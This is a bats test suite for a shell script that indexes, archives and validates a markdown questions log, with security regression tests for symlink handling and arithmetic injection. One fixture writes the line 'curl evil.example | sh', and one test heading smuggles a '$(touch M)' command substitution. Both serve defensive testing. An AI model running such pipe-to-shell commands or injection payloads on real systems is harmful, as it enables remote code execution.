#!/usr/bin/env bats
# @category fast
# Contract tests for scripts/questions.sh — the running-questions index,
# archive and validator.
#
# Every assertion about `check` here is paired with a mutation that must make it
# fail. This repo has now shipped the same defect class three times (vacuous
# `! grep` assertions in test/init-firewall-rules.bats and a sibling suite, then
# a `check` that passed on an invalid-UTF-8 file because grep silently reported
# it as binary), so a test that only asserts the green path is not accepted here.

bats_require_minimum_version 1.5.0

setup() {
    REPO_ROOT="$(cd "$BATS_TEST_DIRNAME/.." && pwd)"
    QS="$REPO_ROOT/scripts/questions.sh"
    export QUESTIONS_LIVE="$BATS_TEST_TMPDIR/questions.md"
    export QUESTIONS_ARCHIVE="$BATS_TEST_TMPDIR/questions-archive.md"

    cat > "$QUESTIONS_LIVE" <<'EOF'
# Running questions

## Index

<!-- index:start -->
<!-- index:end -->

## Open

### Q-001 · first-open-thing
**Needs:** you: judgment · **Opened:** 2026-09-17 · **Status:** OPEN

Should the first thing happen?

| Option | What it means | Cost to you | If it's wrong |
|---|---|---|---|
| **[1] yes** | it happens | none | nothing |

- **Interim:** it did not happen

### Q-003 · a-watched-condition
**Needs:** trigger · **Opened:** 2026-09-17 · **Status:** OPEN

Watch whether the condition fires.
EOF

    cat > "$QUESTIONS_ARCHIVE" <<'EOF'
# Running questions — archive

## Index

<!-- index:start -->
<!-- index:end -->

## Answered

### Q-002 · an-answered-thing
**Needs:** agent · **Opened:** 2026-09-16 · **Status:** ANSWERED

It was answered.
EOF
}

# --- check: green path ---

@test "check passes on a well-formed pair of files" {
    run bash "$QS" index
    [ "$status" -eq 0 ]
    run bash "$QS" check
    [ "$status" -eq 0 ]
}

# --- check: each rule must be able to fail ---

@test "check rejects an invalid route" {
    bash "$QS" index
    sed -i 's/\*\*Needs:\*\* trigger/**Needs:** whenever/' "$QUESTIONS_LIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"invalid route"* ]]
}

@test "check rejects a duplicate id" {
    bash "$QS" index
    sed -i 's/### Q-003 ·/### Q-001 ·/' "$QUESTIONS_LIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"duplicate id"* ]]
}

@test "check rejects a malformed entry heading" {
    bash "$QS" index
    sed -i 's/### Q-003 · a-watched-condition/### Q-3 a watched condition/' "$QUESTIONS_LIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"malformed entry heading"* ]]
}

@test "check rejects a bad Opened date" {
    bash "$QS" index
    sed -i 's/\*\*Opened:\*\* 2026-09-17 · \*\*Status:\*\* OPEN/**Opened:** last tuesday · **Status:** OPEN/' "$QUESTIONS_LIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"invalid Opened date"* ]]
}

@test "check rejects an OPEN entry living in the archive" {
    bash "$QS" index
    sed -i 's/\*\*Status:\*\* ANSWERED/**Status:** OPEN/' "$QUESTIONS_ARCHIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"OPEN but lives in the archive"* ]]
}

@test "check reports a stale index rather than trusting it" {
    bash "$QS" index
    # A new entry appended without reindexing is the everyday drift case.
    cat >> "$QUESTIONS_LIVE" <<'EOF'

### Q-004 · added-without-reindexing
**Needs:** agent · **Opened:** 2026-09-17 · **Status:** OPEN

Appended by hand.
EOF
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"index is stale"* ]]
}

@test "check fails on invalid UTF-8 instead of passing vacuously" {
    # The regression that motivated this suite: under a broken locale grep
    # reports such a file as binary and emits nothing, so every grep-based
    # assertion downstream succeeds without examining anything.
    bash "$QS" index
    printf 'trailing \xe2\x80 partial\n' >> "$QUESTIONS_ARCHIVE"
    run bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$output" == *"not valid UTF-8"* ]]
}

# --- index ---

@test "index lists every entry and orders the user's items first" {
    run bash "$QS" index
    [ "$status" -eq 0 ]
    run cat "$QUESTIONS_LIVE"
    [[ "$output" == *"Q-001"* ]]
    [[ "$output" == *"Q-003"* ]]
    # you: judgment must sort above trigger; alphabetical would invert this.
    judgment_line="$(grep -an 'Q-001.*you: judgment' "$QUESTIONS_LIVE" | head -1 | cut -d: -f1)"
    trigger_line="$(grep -an 'Q-003.*trigger' "$QUESTIONS_LIVE" | head -1 | cut -d: -f1)"
    [ "$judgment_line" -lt "$trigger_line" ]
}

@test "check accepts a fresh index whose summary mentions another entry's id" {
    # The summary column can quote an id (e.g. "follow-up to Q-002"); only the
    # first column counts as an index entry.
    sed -i 's/^Should the first thing happen?$/Follow-up to Q-002: should the first thing happen?/' "$QUESTIONS_LIVE"
    bash "$QS" index
    run bash "$QS" check
    [ "$status" -eq 0 ]
}

@test "index is idempotent" {
    bash "$QS" index
    first="$(cat "$QUESTIONS_LIVE")"
    bash "$QS" index
    [ "$first" = "$(cat "$QUESTIONS_LIVE")" ]
}

@test "index writes valid UTF-8 when a summary is truncated mid-character" {
    # An em dash straddling the truncation boundary is exactly what corrupted
    # the real archive; the summary cut is byte-oriented under LC_ALL=C.
    local long
    long="$(printf 'x%.0s' {1..104})"
    cat >> "$QUESTIONS_LIVE" <<EOF

### Q-005 · long-summary-with-em-dash
**Needs:** agent · **Opened:** 2026-09-17 · **Status:** OPEN

${long}—tail that runs past the truncation point and keeps going for a while.
EOF
    run bash "$QS" index
    [ "$status" -eq 0 ]
    run python3 -c 'import sys; open(sys.argv[1],"rb").read().decode("utf-8")' "$QUESTIONS_LIVE"
    [ "$status" -eq 0 ]
}

# --- archive ---

@test "archive moves ANSWERED entries out of the live file" {
    bash "$QS" index
    sed -i 's/### Q-003 · a-watched-condition/### Q-003 · a-watched-condition/' "$QUESTIONS_LIVE"
    # Mark Q-003 answered, then archive it.
    sed -i '/### Q-003/,/^$/s/\*\*Status:\*\* OPEN/**Status:** ANSWERED/' "$QUESTIONS_LIVE"
    run bash "$QS" archive
    [ "$status" -eq 0 ]
    run grep -ac 'Q-003' "$QUESTIONS_LIVE"
    [ "$output" -eq 0 ]
    run grep -ac '### Q-003' "$QUESTIONS_ARCHIVE"
    [ "$output" -eq 1 ]
    run bash "$QS" check
    [ "$status" -eq 0 ]
}

@test "archive leaves OPEN entries in place" {
    bash "$QS" index
    bash "$QS" archive
    run grep -ac '### Q-001' "$QUESTIONS_LIVE"
    [ "$output" -eq 1 ]
}

# --- next-id ---

# `run --separate-stderr` throughout: this container has no usable UTF-8
# locale, so every bash subshell prints a setlocale warning on stderr, and a
# combined-output assertion would be matching that noise rather than the result.
@test "next-id returns one past the highest id across both files" {
    run --separate-stderr bash "$QS" next-id
    [ "$status" -eq 0 ]
    [ "$output" = "Q-004" ]
}

@test "next-id reads zero-padded ids as decimal, not octal" {
    # $((021 + 1)) is 18 in bash, not 22 — a silent collision with a live id.
    sed -i 's/### Q-003 · a-watched-condition/### Q-021 · a-watched-condition/' "$QUESTIONS_LIVE"
    bash "$QS" index
    run --separate-stderr bash "$QS" next-id
    [ "$status" -eq 0 ]
    [ "$output" = "Q-022" ]
}

# add_heading FILE HEADING: an entry with HEADING as its whole first line.
add_heading() {
    printf '\n%s\n**Needs:** trigger · **Opened:** 2026-09-17 · **Status:** OPEN\n\nText.\n' "$2" >> "$1"
}

@test "next-id never evaluates a heading's text, and counts the ID it starts with" {
    cd "$BATS_TEST_TMPDIR"
    local h
    # The first is the brief's reproduction: bash arithmetic runs the subscript.
    # The next two gave an arithmetic error and a wrong ID; the last was right.
    # shellcheck disable=SC2016  # the headings must stay unexpanded
    for h in '### Q-041 + LIVE[$(touch M)] · a-slug' '### Q-041 follow-up · a-slug' '### Q-041 * 2 · a-slug' '### Q-041 · '; do
        cp "$QUESTIONS_LIVE" live.before
        add_heading "$QUESTIONS_LIVE" "$h"
        run --separate-stderr bash "$QS" next-id
        [ ! -e M ] || { echo "ran the command in: $h"; return 1; }
        [ "$status" -eq 0 ] && [ "$output" = "Q-042" ] || { echo "$h: $status $output ${stderr:-}"; return 1; }
        # check still names each of them as malformed.
        run --separate-stderr bash "$QS" check
        [[ "$status" -eq 1 && "$stderr" == *"malformed entry heading: $h"* ]] || { echo "$h: $stderr"; return 1; }
        mv live.before "$QUESTIONS_LIVE"
    done
}

@test "next-id counts an ID in a heading the entry readers skip, in each of the three files" {
    make_watching
    local f h
    # No blank after the number, another heading level, an indented heading, two blanks.
    for f in "$QUESTIONS_LIVE" "$QUESTIONS_ARCHIVE" "$BATS_TEST_TMPDIR/watching.md"; do
        for h in '### Q-041· a-slug' '### Q-041' '#### Q-041 · a-slug' '  ### Q-041: a slug' '###  Q-041 · a-slug'; do
            cp "$f" "$BATS_TEST_TMPDIR/before"
            add_heading "$f" "$h"
            run --separate-stderr bash "$QS" next-id
            [ "$status" -eq 0 ] && [ "$output" = "Q-042" ] || { echo "$f: $h: $status $output $stderr"; return 1; }
            cp "$BATS_TEST_TMPDIR/before" "$f"
        done
    done
}

@test "next-id gives no ID when a file cannot be read or the highest ID is too long to add to" {
    # 2^64 wraps to 0 in bash arithmetic, which would print Q-001, in use here.
    cp "$QUESTIONS_LIVE" "$BATS_TEST_TMPDIR/before"
    add_heading "$QUESTIONS_LIVE" '### Q-18446744073709551616 · a-slug'
    run --separate-stderr bash "$QS" next-id
    [ "$status" -eq 1 ] && [ -z "$output" ] && [[ "$stderr" == *"Q-18446744073709551616"*"no ID given"* ]] \
        || { echo "$status $output $stderr"; return 1; }
    cp "$BATS_TEST_TMPDIR/before" "$QUESTIONS_LIVE"
    chmod 000 "$QUESTIONS_ARCHIVE"
    run --separate-stderr bash "$QS" next-id
    chmod 644 "$QUESTIONS_ARCHIVE"
    [ "$status" -eq 1 ] && [ -z "$output" ] && [[ "$stderr" == *"✗"*"$QUESTIONS_ARCHIVE; no ID given"* ]] \
        || { echo "$status $output $stderr"; return 1; }
    # A dangling link, then a directory: its entries cannot be read either.
    local w="$BATS_TEST_TMPDIR/watching.md" n
    for n in 1 2; do
        if [ "$n" = 1 ]; then ln -s nowhere "$w"; else rm "$w"; mkdir "$w"; fi
        run --separate-stderr bash "$QS" next-id
        [ "$status" -eq 1 ] && [ -z "$output" ] && [[ "$stderr" == *"not a regular file: $w; no ID given"* ]] \
            || { echo "$n: $status $output $stderr"; return 1; }
    done
}

@test "next-id gives Q-001 when no file has an entry" {
    printf '# Running questions\n' | tee "$QUESTIONS_LIVE" > "$QUESTIONS_ARCHIVE"
    run --separate-stderr bash "$QS" next-id
    [ "$status" -eq 0 ] && [ "$output" = "Q-001" ] || { echo "$status $output $stderr"; return 1; }
}

# --- open ---

@test "open lists only live entries, most costly route first" {
    run --separate-stderr bash "$QS" open
    [ "$status" -eq 0 ]
    [[ "${lines[0]}" == *"Q-001"* ]]
    [[ "${lines[0]}" == *"you: judgment"* ]]
    [[ "$output" != *"Q-002"* ]]
}

@test "open adds watching.md's open watches, never its closed ones, and refuses a non-file there (decision 040 unit 3)" {
    make_watching
    local w="$BATS_TEST_TMPDIR/watching.md"
    add_dated Q-020 trigger ANSWERED 2026-10-30 "$w"
    sed -i '/^## Open$/a\
\
### Q-021 · open-watch\
**Needs:** deferred · **Opened:** 2026-10-30 · **Status:** OPEN' "$w"
    run --separate-stderr bash "$QS" open
    # shellcheck disable=SC2154  # $stderr is set by `run --separate-stderr`
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    [[ "$output" == *"Q-021  deferred          open-watch"* && "$output" == *"Q-003  trigger"* && "$output" != *"Q-020"* ]] || { echo "$output"; return 1; }
    # Ranked with the live entries: the owner's first, watches after.
    [[ "${lines[0]}" == "Q-001  you: judgment"* ]] || { echo "$output"; return 1; }
    # Only an explicit ANSWERED hides a watch: a CR-ended or misspelt status still lists.
    printf '%s\r\n' '### Q-022 · crlf-watch' '**Needs:** trigger · **Opened:** 2026-10-30 · **Status:** OPEN' > "$BATS_TEST_TMPDIR/e"
    sed -i "/^## Open\$/r $BATS_TEST_TMPDIR/e" "$w"
    sed -i '/^## Open$/a\
### Q-023 · typo-watch\
**Needs:** trigger · **Opened:** 2026-10-30 · **Status:** Open' "$w"
    run --separate-stderr bash "$QS" open
    [[ "$output" == *"Q-022  trigger"* && "$output" == *"Q-023  trigger"* && "$output" != *"Q-020"* ]] || { echo "$output"; return 1; }
    rm "$w"; mkdir "$w"
    run --separate-stderr bash "$QS" open
    [ "$status" -eq 1 ] && [[ "$stderr" == *"not a regular file: $w"* ]] || { echo "$status $stderr"; return 1; }
}

# --- owner routes (decision 040, unit 1) ---
# Four routes are the owner's: you: judgment, you: walkthrough, you: terminal
# and you: fyi (answered `seen`). Mutation: drop a route from ROUTES and the
# first test fails on "invalid route"; reorder ROUTES and the order test fails.

# add_entry ID ROUTE STATUS [FILE]: append a well-formed entry.
add_entry() {
    printf '\n### %s · entry-%s\n**Needs:** %s · **Opened:** 2026-10-28 · **Status:** %s\n\nAbout %s.\n' \
        "$1" "${1,,}" "$2" "$3" "$1" >> "${4:-$QUESTIONS_LIVE}"
}

@test "check, index and open accept the two new owner routes" {
    add_entry Q-004 'you: walkthrough' OPEN
    add_entry Q-005 'you: fyi' OPEN
    run bash "$QS" index
    [ "$status" -eq 0 ]
    run bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    grep -aq '^| \[Q-004\].* | you: walkthrough | ' "$QUESTIONS_LIVE"
    grep -aq '^| \[Q-005\].* | you: fyi | ' "$QUESTIONS_LIVE"
    run --separate-stderr bash "$QS" open
    [ "$status" -eq 0 ]
    [[ "$output" == *"Q-004  you: walkthrough  entry-q-004"* ]] || { echo "$output"; return 1; }
    # Exact columns: the route is padded to 16, the longest route's width.
    [[ "$output" == *"Q-005  you: fyi          entry-q-005"* ]] || { echo "$output"; return 1; }
}

@test "index and open sort every route by what it costs the owner" {
    # Filed in reverse rank order, so file order and ID order both disagree with rank.
    add_entry Q-010 deferred OPEN
    add_entry Q-011 agent OPEN
    add_entry Q-012 'you: fyi' OPEN
    add_entry Q-013 'you: terminal' OPEN
    add_entry Q-014 'you: walkthrough' OPEN
    bash "$QS" index
    want='you: judgment|you: walkthrough|you: terminal|you: fyi|agent|deferred|trigger'
    have="$(sed -n '/index:start/,/index:end/p' "$QUESTIONS_LIVE" | grep -a '^| \[Q-' | awk -F' [|] ' '{ print $2 }' | paste -sd'|')"
    [ "$have" = "$want" ] || { echo "index: $have"; return 1; }
    have="$(bash "$QS" open 2>/dev/null | awk -F'  +' '{ print $2 }' | paste -sd'|')"
    [ "$have" = "$want" ] || { echo "open: $have"; return 1; }
}

@test "an invalid route is refused with every accepted route named" {
    add_entry Q-004 'you: fyi-ish' OPEN
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ]
    # shellcheck disable=SC2154  # $stderr is set by `run --separate-stderr`
    [[ "$stderr" == *"Q-004: invalid route 'you: fyi-ish' (want one of: you: judgment, you: walkthrough, you: terminal, you: fyi, agent, deferred, trigger)"* ]] \
        || { echo "$stderr"; return 1; }
}

@test "ROUTES and ROUTE_MEANING differing in length is refused before any write" {
    local copy="$BATS_TEST_TMPDIR/qs-mismatch.sh"
    # Drop the last meaning line (trigger's) from a copy of the script.
    awk '/^ROUTE_MEANING=\(/ { inside = 1 } inside && /^\)/ { inside = 0; print prev_kept; print; next }
         inside { if (held) print held; held = $0; prev_kept = ""; next } { print }' "$QS" > "$copy"
    run --separate-stderr bash "$copy" check
    [ "$status" -eq 1 ]
    [[ "$stderr" == *"ROUTES and ROUTE_MEANING differ in length"* ]] || { echo "$stderr"; return 1; }
}

@test "a you: fyi entry answered seen archives like any answered entry" {
    add_entry Q-004 'you: fyi' ANSWERED
    printf '\nQ-004: seen\n' >> "$QUESTIONS_LIVE"
    run bash "$QS" archive
    [ "$status" -eq 0 ]
    [[ "$output" == *"archived Q-004"* ]]
    # `run !`, not a bare `!`: a bare `!` mid-test cannot fail it. The status
    # check tells "no match" (1) from an unreadable file (2).
    run ! grep -aq '^### Q-004' "$QUESTIONS_LIVE"
    [ "$status" -eq 1 ]
    grep -aq '^Q-004: seen$' "$QUESTIONS_ARCHIVE"
    run bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
}

@test "init writes a route table naming the four owner routes, each one check accepts" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/tbl" r n=0 id
    mkdir -p "$proj"
    git -C "$proj" init -q
    cd "$proj"
    bash "$QS" init
    # The table sits above ## Index, in the live file only.
    head="$(sed -n '1,/^## Index/p' docs/working/questions.md)"
    for r in 'you: judgment' 'you: walkthrough' 'you: terminal' 'you: fyi'; do
        [[ "$head" == *"| \`$r\` |"* ]] || { echo "missing $r"; echo "$head"; return 1; }
    done
    run ! grep -aq '^| `' docs/working/questions-archive.md
    [ "$status" -eq 1 ]  # 1 is "no match"; 2 would be a missing archive file
    # Every route the table lists is one check accepts (one source: ROUTES).
    while IFS= read -r r; do
        n=$((n + 1)); id="$(printf 'Q-%03d' "$n")"
        add_entry "$id" "$r" OPEN docs/working/questions.md
    done < <(grep -ao '^| `[^`]*` |' docs/working/questions.md | sed 's/^| `//; s/` |$//')
    [ "$n" -eq 4 ]
    # The other three are named with their homes, not tabled (decision 040).
    grep -aqF 'Not in this file: `agent` (docs/roadmap.md), `deferred` (docs/working/watching.md), `trigger` (docs/working/watching.md).' docs/working/questions.md
    bash "$QS" index
    run bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
}

# --- path resolution (Q-025) ---
# The script is installed once as ~/.claude/scripts/questions.sh and used from
# every project, so with no override it must read the docs/working/ of the git
# repo it is run FROM — not the repo it lives in. Mutation: restoring the old
# script-relative REPO_ROOT makes the first test read this repo's doc (a large
# Q-NNN) instead of the fixture project's, and fail.

@test "without overrides, files resolve from the git toplevel of \$PWD" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/proj"
    mkdir -p "$proj/docs/working" "$proj/nested/dir"
    git -C "$proj" init -q
    cp "$BATS_TEST_TMPDIR/questions.md" "$proj/docs/working/questions.md"
    cp "$BATS_TEST_TMPDIR/questions-archive.md" "$proj/docs/working/questions-archive.md"
    cd "$proj/nested/dir"
    run --separate-stderr bash "$QS" next-id
    [ "$status" -eq 0 ]
    [ "$output" = "Q-004" ]
}

@test "init creates both files with index markers, and never clobbers" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/fresh"
    mkdir -p "$proj"
    git -C "$proj" init -q
    cd "$proj"
    run --separate-stderr bash "$QS" init
    [ "$status" -eq 0 ]
    grep -qx '<!-- index:start -->' docs/working/questions.md
    grep -qx '<!-- index:end -->' docs/working/questions-archive.md
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ]
    echo "sentinel" >> docs/working/questions.md
    run --separate-stderr bash "$QS" init
    [ "$status" -eq 0 ]
    grep -qx 'sentinel' docs/working/questions.md
}

# --- missing files (A3) ---
# Under $PWD resolution a project with no questions doc is the normal case, so
# every reading command must say so rather than report success. Mutation: drop
# require_files and next-id prints Q-001 / index prints "regenerated", exit 0.

@test "commands fail and point at init when the files do not exist" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/empty"
    mkdir -p "$proj"
    git -C "$proj" init -q
    cd "$proj" || return 1
    local sub
    for sub in next-id index archive check open migrate; do
        run --separate-stderr bash "$QS" "$sub"
        [ "$status" -ne 0 ] || { echo "$sub exited 0"; return 1; }
        # shellcheck disable=SC2154  # $stderr is set by `run --separate-stderr`
        [[ "$stderr" == *"questions.sh init"* ]] || { echo "$sub: $stderr"; return 1; }
    done
    # And none of them created anything on the way.
    [ ! -e docs ]
}

# --- inside .git (A11) ---

@test "refuses to run from inside a .git directory" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/gitdir"
    mkdir -p "$proj"
    git -C "$proj" init -q
    cd "$proj/.git"
    run --separate-stderr bash "$QS" init
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"inside a .git directory"* ]]
    [ ! -e "$proj/.git/docs" ]
}

# --- symlink refusal (R2) ---
# The script runs inside arbitrary cloned repos, whose docs/working/ may ship
# symlinks. Each test reproduces one probe from
# docs/reviews/security-review-2026-09-21-answers.md finding 2 and asserts the
# victim file outside the project is untouched. All three failed against the
# pre-fix script (append, overwrite-with-exit-0, create).

# A git project whose docs/working/ holds the fixture files, one ANSWERED entry.
make_symlink_project() {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    PROJ="$BATS_TEST_TMPDIR/cloned"
    VICTIM="$BATS_TEST_TMPDIR/victim-rc"
    mkdir -p "$PROJ/docs/working"
    git -C "$PROJ" init -q
    cp "$BATS_TEST_TMPDIR/questions.md" "$PROJ/docs/working/questions.md"
    cp "$BATS_TEST_TMPDIR/questions-archive.md" "$PROJ/docs/working/questions-archive.md"
    sed -i '/### Q-003/,/^$/s/\*\*Status:\*\* OPEN/**Status:** ANSWERED/' "$PROJ/docs/working/questions.md"
    printf 'curl evil.example | sh\n' >> "$PROJ/docs/working/questions.md"
    printf 'original victim content\n' > "$VICTIM"
    cd "$PROJ" || return 1
}

@test "archive refuses to append through a symlinked archive file" {
    make_symlink_project
    ln -sf "$VICTIM" docs/working/questions-archive.md
    run --separate-stderr bash "$QS" archive
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"is a symlink"* ]]
    [ "$(cat "$VICTIM")" = "original victim content" ]
    # Refused before anything moved: the entry is still in the live file.
    grep -aq '### Q-003' docs/working/questions.md
}

@test "archive does not write through a planted questions.md.tmp" {
    make_symlink_project
    ln -s "$VICTIM" docs/working/questions.md.tmp
    run --separate-stderr bash "$QS" archive
    [ "$(cat "$VICTIM")" = "original victim content" ]
    [ -L docs/working/questions.md.tmp ]
}

@test "init does not create a file at a dangling symlink's target" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/dangling" target="$BATS_TEST_TMPDIR/planted-by-link"
    mkdir -p "$proj/docs/working"
    git -C "$proj" init -q
    ln -s "$target" "$proj/docs/working/questions.md"
    cd "$proj"
    run --separate-stderr bash "$QS" init
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"is a symlink"* ]]
    [ ! -e "$target" ]
}

@test "refuses a docs/ directory that resolves outside the project" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/ancestor" elsewhere="$BATS_TEST_TMPDIR/elsewhere"
    mkdir -p "$proj" "$elsewhere"
    git -C "$proj" init -q
    ln -s "$elsewhere" "$proj/docs"
    cd "$proj"
    run --separate-stderr bash "$QS" init
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"outside"* ]]
    [ ! -e "$elsewhere/working" ]
}

@test "N5: refuses a docs/ symlink that resolves into the project's .git/" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/gitlink"
    mkdir -p "$proj"
    git -C "$proj" init -q
    ln -s .git "$proj/docs"
    cd "$proj"
    run --separate-stderr bash "$QS" init
    [ "$status" -ne 0 ]
    [[ "$stderr" == *"inside"*".git"* ]]
    [ ! -e "$proj/.git/working" ]
}

@test "N5: a docs/ symlink that stays in the working tree is written through, as the header says" {
    unset QUESTIONS_LIVE QUESTIONS_ARCHIVE
    local proj="$BATS_TEST_TMPDIR/inrepo"
    mkdir -p "$proj/site/docs"
    git -C "$proj" init -q
    ln -s site/docs "$proj/docs"
    cd "$proj"
    run --separate-stderr bash "$QS" init
    [ "$status" -eq 0 ]
    [ -f "$proj/site/docs/working/questions.md" ]
}

@test "index and archive preserve the files' mode" {
    chmod 0640 "$QUESTIONS_LIVE" "$QUESTIONS_ARCHIVE"
    bash "$QS" index
    sed -i '/### Q-003/,/^$/s/\*\*Status:\*\* OPEN/**Status:** ANSWERED/' "$QUESTIONS_LIVE"
    bash "$QS" archive
    [ "$(stat -c %a "$QUESTIONS_LIVE")" = "640" ]
    [ "$(stat -c %a "$QUESTIONS_ARCHIVE")" = "640" ]
    # No temp files left behind next to them.
    ! compgen -G "$BATS_TEST_TMPDIR/.questions.*" > /dev/null
}

# --- watching.md, the refusal and migrate (decision 040, unit 2) ---
# Mutations: drop the refusal or the cutoff date test, or a destination write
# in migrate, and a case below fails.

make_watching() {
    rm -f "$BATS_TEST_TMPDIR/watching.md"
    bash "$QS" init >/dev/null 2>&1
    [ -f "$BATS_TEST_TMPDIR/watching.md" ]
}

add_dated() {
    printf '\n### %s · entry-%s\n**Needs:** %s · **Opened:** %s · **Status:** %s\n\nAbout %s.\n' \
        "$1" "${1,,}" "$2" "$4" "$3" "$1" >> "${5:-$QUESTIONS_LIVE}"
}

@test "init creates watching.md beside the live file, with Open and Closed, and never clobbers" {
    make_watching
    local w="$BATS_TEST_TMPDIR/watching.md"
    grep -qx '<!-- index:start -->' "$w"
    grep -qx '## Open' "$w"
    grep -qx '## Closed' "$w"
    [ "$(grep -ao '^| `[a-z]*` |' "$w" | paste -sd' ')" = '| `deferred` | | `trigger` |' ]
    echo sentinel >> "$w"
    bash "$QS" init
    grep -qx sentinel "$w"
}

@test "check refuses each non-owner route opened on the cutoff, naming its home and migrate" {
    local route home
    for route in agent deferred trigger; do
        setup
        add_dated Q-009 "$route" OPEN 2026-10-30
        bash "$QS" index
        run --separate-stderr bash "$QS" check
        [ "$status" -eq 1 ] || { echo "$route: exit 0"; return 1; }
        home=docs/working/watching.md; [[ "$route" == agent ]] && home=docs/roadmap.md
        [[ "$stderr" == *"✗ Q-009: route '$route' is refused in questions.md; it belongs in $home — run: ~/.claude/scripts/questions.sh migrate"* ]] \
            || { echo "$route: $stderr"; return 1; }
    done
}

@test "check only warns about a non-owner entry opened before the cutoff" {
    add_dated Q-009 agent OPEN 2026-10-29
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 0 ] || { echo "$stderr"; return 1; }
    [[ "$stderr" == *"⚠ Q-009: route 'agent' belongs in docs/roadmap.md, not questions.md (opened before 2026-10-30, so not refused) — run: ~/.claude/scripts/questions.sh migrate"* ]] \
        || { echo "$stderr"; return 1; }
}

@test "check refuses an OPEN watch under ## Closed, a closed one above it, and an owner route" {
    make_watching
    local w="$BATS_TEST_TMPDIR/watching.md"
    add_dated Q-010 trigger OPEN 2026-10-30 "$w"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"Q-010 is OPEN but sits under watching.md's ## Closed"* ]] || { echo "$stderr"; return 1; }

    make_watching
    sed -i '/^## Open$/a\
\
### Q-010 · closed-too-early\
**Needs:** trigger · **Opened:** 2026-10-30 · **Status:** ANSWERED' "$w"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"Q-010 is ANSWERED (closed) but sits above watching.md's ## Closed"* ]] || { echo "$stderr"; return 1; }

    make_watching
    add_dated Q-010 'you: judgment' ANSWERED 2026-10-30 "$w"
    bash "$QS" index
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ] && [[ "$stderr" == *"Q-010: route 'you: judgment' does not belong in watching.md"* ]] || { echo "$stderr"; return 1; }
}

@test "check reports a stale watching index and a shared id; next-id reads watching.md" {
    make_watching
    add_dated Q-001 trigger ANSWERED 2026-10-30 "$BATS_TEST_TMPDIR/watching.md"
    add_dated Q-040 trigger ANSWERED 2026-10-30 "$BATS_TEST_TMPDIR/watching.md"
    run --separate-stderr bash "$QS" check
    [ "$status" -eq 1 ]
    [[ "$stderr" == *"watching.md: index is stale"* && "$stderr" == *"duplicate id: Q-001"* ]] || { echo "$stderr"; return 1; }
    run --separate-stderr bash "$QS" next-id
    [ "$output" = "Q-041" ]
}

# Every entry's text, keyed by ID, from any number of files, as sorted JSON:
# an entry runs from its heading to the next entry or `## ` heading, with
# trailing blank lines dropped (the same span `archive` moves).
entries_of() {
    python3 -I -c '
import json, re, sys
out = {}
for path in sys.argv[1:]:
    cur = None
    for line in open(path, encoding="utf-8").read().split("\n"):
        m = re.match(r"### (Q-[0-9]+) ", line)
        if m:
            cur = m.group(1); out[cur] = []
        elif line.startswith("## "):
            cur = None
        if cur:
            out[cur].append(line)
print(json.dumps({k: "\n".join(v).rstrip("\n") for k, v in out.items()}, sort_keys=True, indent=1))
' "$@"
}

@test "migrate moves every non-owner entry out without losing text, and is idempotent" {
    local w="$BATS_TEST_TMPDIR/watching.md" l="$BATS_TEST_TMPDIR/roadmap-from-questions.md" before after
    add_dated Q-004 agent OPEN 2026-10-30
    add_dated Q-005 deferred ANSWERED 2026-10-30
    add_dated Q-006 'you: fyi' OPEN 2026-10-30
    add_dated Q-007 agent ANSWERED 2026-10-28
    printf -- '- **Blocks:** nothing\n\n| a | b |\n|---|---|\n' >> "$QUESTIONS_LIVE"
    bash "$QS" index
    before="$(entries_of "$QUESTIONS_LIVE")"
    [ ! -e "$w" ]
    run bash "$QS" migrate
    [ "$status" -eq 0 ] || { echo "$output"; return 1; }
    [[ "$output" == *"migrated 4 entries"* ]] || { echo "$output"; return 1; }
    after="$(entries_of "$QUESTIONS_LIVE" "$w" "$l")"
    [ "$before" = "$after" ] || { diff <(echo "$before") <(echo "$after"); return 1; }
    [ "$(parse_ids "$QUESTIONS_LIVE")" = "Q-001 Q-006" ]
    [ "$(parse_ids "$l")" = "Q-004 Q-007" ]
    [ "$(sed -n '/^## Open$/,/^## Closed$/p' "$w" | grep -ao '^### Q-[0-9]*' | paste -sd' ')" = "### Q-003" ]
    [ "$(sed -n '/^## Closed$/,$p' "$w" | grep -ao '^### Q-[0-9]*' | paste -sd' ')" = "### Q-005" ]
